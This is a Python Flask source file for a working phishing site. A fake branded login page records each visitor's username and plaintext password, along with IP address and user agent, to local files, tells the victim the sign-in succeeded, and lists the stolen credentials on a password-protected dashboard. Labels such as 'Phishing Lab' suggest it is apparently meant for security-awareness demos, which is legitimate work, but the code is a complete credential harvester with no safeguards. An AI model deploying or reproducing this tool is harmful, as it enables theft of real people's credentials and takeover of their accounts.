import datetime
import json
import os
from functools import wraps

from flask import Flask, request, render_template, redirect, url_for

app = Flask(__name__)

# ---- Settings: change these for each demo ----
BRAND_NAME = "Northwind Portal"
DASH_USER = "admin"
DASH_PASS = "changeme123"

DATA_FILE = "captured.json"
LOG_FILE = "captured.log"


def timestamp():
    return datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")


def save_capture(entry):
    entries = []
    if os.path.exists(DATA_FILE):
        try:
            with open(DATA_FILE, "r", encoding="utf-8") as f:
                entries = json.load(f)
        except json.JSONDecodeError:
            entries = []
    entries.append(entry)
    with open(DATA_FILE, "w", encoding="utf-8") as f:
        json.dump(entries, f, indent=2)

    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(
            f"[{entry['time']}] {entry['username']} : {entry['password']} "
            f"| {entry['ip']} | {entry['user_agent']}\n"
        )


def load_captures():
    if not os.path.exists(DATA_FILE):
        return []
    try:
        with open(DATA_FILE, "r", encoding="utf-8") as f:
            return json.load(f)
    except json.JSONDecodeError:
        return []


def check_auth(username, password):
    return username == DASH_USER and password == DASH_PASS


def requires_auth(func):
    @wraps(func)
    def wrapper(*args, **kwargs):
        auth = request.authorization
        if not auth or not check_auth(auth.username or "", auth.password or ""):
            return (
                {"WWW-Authenticate": 'Basic realm="Phishing Lab Dashboard"'},
                401,
            )
        return func(*args, **kwargs)

    return wrapper


@app.route("/")
def login_page():
    return render_template("login.html", brand=BRAND_NAME, message=None)


@app.route("/login", methods=["POST"])
def capture():
    entry = {
        "time": timestamp(),
        "username": request.form.get("username", "").strip(),
        "password": request.form.get("password", ""),
        "ip": request.headers.get("X-Forwarded-For", request.remote_addr),
        "user_agent": request.headers.get("User-Agent", ""),
    }
    save_capture(entry)
    return render_template("login.html", brand=BRAND_NAME, message="Signed in successfully.")


@app.route("/thanks")
def thanks():
    return render_template("thanks.html", brand=BRAND_NAME)


@app.route("/dashboard")
@requires_auth
def dashboard():
    return render_template("dashboard.html", brand=BRAND_NAME, entries=load_captures())


@app.route("/health")
def health():
    return {"status": "ok", "captures": len(load_captures())}


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8000, debug=False)
